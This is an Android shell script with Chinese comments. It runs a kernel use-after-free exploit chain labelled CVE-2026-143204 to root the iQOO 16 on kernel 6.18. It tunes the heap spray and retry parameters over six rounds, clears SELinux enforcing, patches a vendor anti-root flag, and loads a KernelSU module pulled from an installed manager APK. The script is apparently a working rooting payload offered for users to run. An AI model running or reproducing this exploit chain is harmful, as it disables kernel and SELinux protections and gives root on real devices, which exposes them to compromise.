#!/system/bin/sh
# CVE-2026-143204 · iQOO 16 / V2606A / PD2606 · 6.18.21 g9e335
#
# 通过 TCP IPv6 角色切换 UAF 取得 KASLR/受控页，清 SELinux enforcing，再用 UMH
# 启动 root helper。helper 执行 ksu_post.sh：libxwrite3 清 hooks_defend 的
# vroot_authed q4，写 vroot_authed=1，kslate2 以 live kallsyms 调官方
# ksud late-load 加载 LKM（iQOO 16 没有 mrdump，不能沿用 X500 Pro 的 notifier
# 改写路径）。ksud 和 android17-6.18 LKM 都从已安装的 KernelSU / SukiSU Nova
# 管理器 APK 中提取（内核模块的 modinfo name 都是 kernelsu），不在载荷里打包版本；
# 由 Stellar 的 uid-2000 shell 运行。
set -u

DIR="${NAIWA_PAYLOAD_DIR:-$(cd "$(dirname "$0")" && pwd)}"
cd "$DIR" || exit 1

PROFILE="$DIR/profile.json"
EXPLOIT="$DIR/exploit"
HELPER="$DIR/uh"
MARKER="$DIR/marker.txt"

say() { echo "[143204] $*"; }

case "${NAIWA_ROOT_MANAGER_ID:-kernelsu}" in
    kernelsu|sukisu_nova) ;;
    *)
        say "未知 root 管理器：${NAIWA_ROOT_MANAGER_ID:-}；请选择 KernelSU 或 SukiSU Nova"
        exit 1
        ;;
esac

# 已经 Root（同一 boot 二次点击、或 manager 已加载）时直接成功，避免重复跑 UAF。
if [ -x /data/adb/ksu/bin/su ] &&
    timeout 5 /data/adb/ksu/bin/su -c 'id' 2>/dev/null | grep -q 'uid=0'; then
    say "Root 管理器已 Live（/data/adb/ksu/bin/su），跳过 6.18 exploit"
    echo "KSU_STATE READY"
    exit 0
fi

for F in "$PROFILE" "$EXPLOIT" "$HELPER" \
    "$DIR/ksu_post.sh" "$DIR/xwrite3" "$DIR/kslate2" \
    "$DIR/ksyms_off.txt" "$DIR/ko_extract"; do
    [ -r "$F" ] || { say "缺少文件 $F"; exit 1; }
done
chmod 755 "$EXPLOIT" "$HELPER" "$DIR/ksu_post.sh" "$DIR/xwrite3" \
    "$DIR/kslate2" "$DIR/ko_extract" 2>/dev/null

# 上游伪造页里 helper 路径上限 96 字节（含 NUL）。暂存目录足够短，
# 这里显式检查，避免白跑一轮后才在 Stage C 报 ENAMETOOLONG。
if [ "${#HELPER}" -gt 94 ]; then
    say "helper 路径过长（${#HELPER} 字节）：$HELPER"
    exit 1
fi

say "profile=$PROFILE"
say "helper=$HELPER"
say "post=ksu_post.sh (xwrite3 -> vroot_authed -> ksud late-load)"
say "kernel=$(uname -r)"
say "manager=${NAIWA_ROOT_MANAGER_ID:-kernelsu} package=${NAIWA_ROOT_MANAGER_PACKAGE:-me.weishu.kernelsu}"

# 先只加载 profile 并核对 uname/page_size；失败就不进入 UAF。
if ! "$EXPLOIT" --profile "$PROFILE" --check; then
    say "profile 校验失败（内核 release 或页大小不匹配）"
    exit 1
fi

# 所有链统一：从已安装的 root 管理器 APK 提取 ksud，再由该 ksud 解出它内嵌的
# android17-6.18 LKM；载荷里不再打包 ksud / kernelsu.ko，保证管理器与模块版本一致。
PKG="${NAIWA_ROOT_MANAGER_PACKAGE:-me.weishu.kernelsu}"
APK="$(pm path "$PKG" 2>/dev/null | sed -n 's/^package://p' | head -n 1)"
if [ -z "$APK" ]; then
    for F in /data/app/*/"$PKG"-*/base.apk /data/app/*/"$PKG"/base.apk; do
        [ -r "$F" ] && APK="$F" && break
    done
fi
[ -n "$APK" ] || { say "找不到已安装的 root 管理器 APK（$PKG）；请安装官方 KernelSU 管理器"; exit 1; }
say "manager apk=$APK"

KSUD="$DIR/ksud"
KO="$DIR/kernelsu.ko"
rm -f "$KSUD" "$KO"
KSUD_SRC=""
ADIR="$(dirname "$APK")"
for LD in "$ADIR/lib/arm64" "$ADIR/lib/arm64-v8a"; do
    [ -d "$LD" ] || continue
    for F in "$LD"/*.so; do
        [ -f "$F" ] || continue
        SZ="$(wc -c < "$F" 2>/dev/null || echo 0)"
        [ "$SZ" -ge 2000000 ] || continue
        cp -f "$F" "$KSUD" 2>/dev/null || continue
        chmod 755 "$KSUD" 2>/dev/null || continue
        if timeout 5 "$KSUD" --version 2>/dev/null | grep -qiE 'uapi|ksud|kernelsu|sukisu'; then
            KSUD_SRC="$F"
            break
        fi
        rm -f "$KSUD"
    done
    [ -n "$KSUD_SRC" ] && break
done
if [ -z "$KSUD_SRC" ] && command -v unzip >/dev/null 2>&1; then
    for Z in \
        lib/arm64-v8a/librtcnetjmwt.so \
        lib/arm64/librtcnetjmwt.so \
        lib/arm64-v8a/libksud.so \
        lib/arm64-v8a/libksud_lib.so \
        lib/arm64-v8a/libksud64.so \
        lib/arm64-v8a/libksu.so \
        lib/arm64/libksud.so; do
        unzip -p "$APK" "$Z" > "$KSUD" 2>/dev/null
        if [ -s "$KSUD" ] && chmod 755 "$KSUD" 2>/dev/null &&
            timeout 5 "$KSUD" --version 2>/dev/null | grep -qiE 'uapi|ksud|kernelsu|sukisu'; then
            KSUD_SRC="$APK:$Z"
            break
        fi
        rm -f "$KSUD"
    done
fi
[ -n "$KSUD_SRC" ] || { say "管理器 APK 中没有找到可执行的 ksud（$APK）；请更新官方 KernelSU 管理器后重试"; exit 1; }
say "ksud=$KSUD_SRC version=$(timeout 5 "$KSUD" --version 2>/dev/null | head -n 1)"

MODNAME="$(grep -a -o 'android17-6\.18[A-Za-z0-9_.-]*\.ko' "$KSUD" 2>/dev/null | head -n 1)"
[ -n "$MODNAME" ] || MODNAME='android17-6.18_kernelsu.ko'
"$KSUD" debug extract-binary "$MODNAME" "$KO" > "$DIR/manager_extract.log" 2>&1
EXTRACT_RC="$?"
if [ "$EXTRACT_RC" -ne 0 ] || [ ! -s "$KO" ]; then
    "$DIR/ko_extract" "$KSUD" "$KO" "6.18" > "$DIR/ko_extract.log" 2>&1
    EXTRACT_RC="$?"
fi
if [ "$EXTRACT_RC" -ne 0 ] || [ ! -s "$KO" ]; then
    say "管理器 APK 中没有可用的 $MODNAME（已安装管理器可能不包含 6.18 LKM）"
    say "请把官方 KernelSU 管理器更新到包含 android17-6.18 LKM 的版本（参考链路使用 v3.3.2）后重试"
    tail -10 "$DIR/manager_extract.log" 2>/dev/null
    tail -10 "$DIR/ko_extract.log" 2>/dev/null
    exit 1
fi
say "manager LKM extracted name=$MODNAME size=$(wc -c < "$KO" 2>/dev/null)"

# iQOO 16 参考链推荐开机满 305 秒再跑 LPE Tool；本链的 UMH Stage A/B/C 与
# 后段已独立验证，且不再启动 LPE root server。按用户要求把默认开机等待缩短为
# 默认不等待开机时间（0）；仍可用 NAIWA_6_18_MIN_UPTIME=90/305 兜底。
MIN_UPTIME="${NAIWA_6_18_MIN_UPTIME:-0}"
case "$MIN_UPTIME" in ''|*[!0-9]*) MIN_UPTIME=0 ;; esac
UP="$(cat /proc/uptime 2>/dev/null | cut -d. -f1)"
case "$UP" in ''|*[!0-9]*) UP=0 ;; esac
while [ "$UP" -lt "$MIN_UPTIME" ]; do
    say "等待开机满 ${MIN_UPTIME} 秒（当前 ${UP}s；参考链原为 305s，已缩短）"
    sleep 5
    UP="$(cat /proc/uptime 2>/dev/null | cut -d. -f1)"
    case "$UP" in ''|*[!0-9]*) UP=0 ;; esac
done

# 同一 boot 只允许尝试一次：失败后 UAF keeper/xwrite 仍持有内核引用，
# 必须在正常重启后重试（不能强杀、不能同 boot 叠跑）。
BOOTID="$(cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d ' \r\n')"
BOOTTAG=/data/local/tmp/naiwa-cve143204.last_boot
if [ -n "$BOOTID" ] && [ -f "$BOOTTAG" ]; then
    OLDBOOT="$(cat "$BOOTTAG" 2>/dev/null | tr -d ' \r\n')"
    if [ "$OLDBOOT" = "$BOOTID" ]; then
        say "本 boot 已经执行过 6.18 CVE-2026-143204 链；请正常重启手机后再试，不要强杀驻留进程"
        exit 1
    fi
fi
[ -n "$BOOTID" ] && printf '%s\n' "$BOOTID" > "$BOOTTAG" 2>/dev/null

export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin
export HOME="$DIR" TMPDIR="$DIR"
# 上游 spray 需要较多的 fd；尽量把 soft 拉到 hard（失败也无妨）。
ulimit -n 524288 2>/dev/null || :
export UAR_UNLOAD_GUARD=0
export UAR_EXIT_AFTER_DONE=1
export STAGE_BANDS=1
export COOL_MS=0
export STORM_TIMERS=6000
export STORM_LEAD_US=15000
export STORM_SEND_BEFORE_US=80
export LEAK_ATTEMPTS=32
export GATE_ATTEMPTS=32
export LEAD_US=100
export Q_REL_PRE=1
export LANE_SPIN_GO=1
export Q_WAKE_FIRST=1
export DECOY_INCOMPLETE_RETRY=1
if [ -n "${NAIWA_ROOT_MANAGER_PACKAGE:-}" ]; then
    export KSU_PACKAGE="$NAIWA_ROOT_MANAGER_PACKAGE"
fi

# 上游 App 的端口/delay 轮换参数；一旦进入 root helper（STAGE C）就不再
# 自动重跑（xwrite/ksud 失败需要重启，不能同 boot 叠跑）。
ROUND=1
while [ "$ROUND" -le 6 ]; do
    case "$ROUND" in
        1) SHIFT=0; DELAY=75 ;;
        2) SHIFT=1000; DELAY=75 ;;
        3) SHIFT=2000; DELAY=50 ;;
        4) SHIFT=3000; DELAY=90 ;;
        5) SHIFT=4000; DELAY=60 ;;
        *) SHIFT=5000; DELAY=75 ;;
    esac
    export PORT_SHIFT="$SHIFT"
    export DELAY_US="$DELAY"
    # Stage A 外层 attempt 的延迟序列：先按轮次用经验值，失败后尽快扫过
    # 引擎的各档延迟（75/300 连续失败时不要一直重复这两个值）。
    export DELAY_SEQ="$DELAY,150,100,200,50,125,175,250,300,75,150,100,200,300,250,125"
    if [ $((ROUND % 2)) -eq 1 ]; then
        export NO_ROT=1
    else
        unset NO_ROT
    fi
    rm -f "$MARKER" "$MARKER.slide" "$DIR/run.log"
    say "========== 第 $ROUND/6 轮 portShift=$SHIFT delay=$DELAY cpus=auto/$([ $((ROUND % 2)) -eq 1 ] && echo fixed || echo rot) =========="

    "$EXPLOIT" --profile "$PROFILE" --helper "$HELPER" --marker "$MARKER" 2>&1 | tee "$DIR/run.log"
    # 管线退出码是 tee 的；成败以 marker / 输出里的判定行为准。
    if grep -q 'RESULT=KSU_LIVE' "$MARKER" 2>/dev/null ||
        grep -q 'UMH_RESULT_LIVE=1' "$DIR/run.log" 2>/dev/null; then
        say "KSU_STATE READY · KernelSU LKM 已 Live（${NAIWA_ROOT_MANAGER_ID:-kernelsu}）"
        exit 0
    fi
    if grep -q 'KSU_HELPER_DONE' "$MARKER" 2>/dev/null ||
        grep -q 'UMH_HELPER_DONE=1' "$DIR/run.log" 2>/dev/null; then
        say "root helper 已执行但 KSU 未 Live（可能是 vroot q4 未清、hooks_defend/固件不匹配或管理器版本不是 KernelSU v3.3.2）"
        say "本 boot 不再自动重试；请把完整日志发给作者，并正常重启手机后再试，不要强杀驻留进程"
        echo "KSU_STATE FAIL"
        exit 1
    fi
    say "第 $ROUND 轮未完成（未看到 KSU_LIVE）；不要强制结束可能仍在驻留的进程"
    ROUND=$((ROUND + 1))
    [ "$ROUND" -le 6 ] && sleep 3
done

say "6 轮均未完成；请正常重启手机后再试，不要强杀驻留进程"
echo "KSU_STATE FAIL"
exit 1
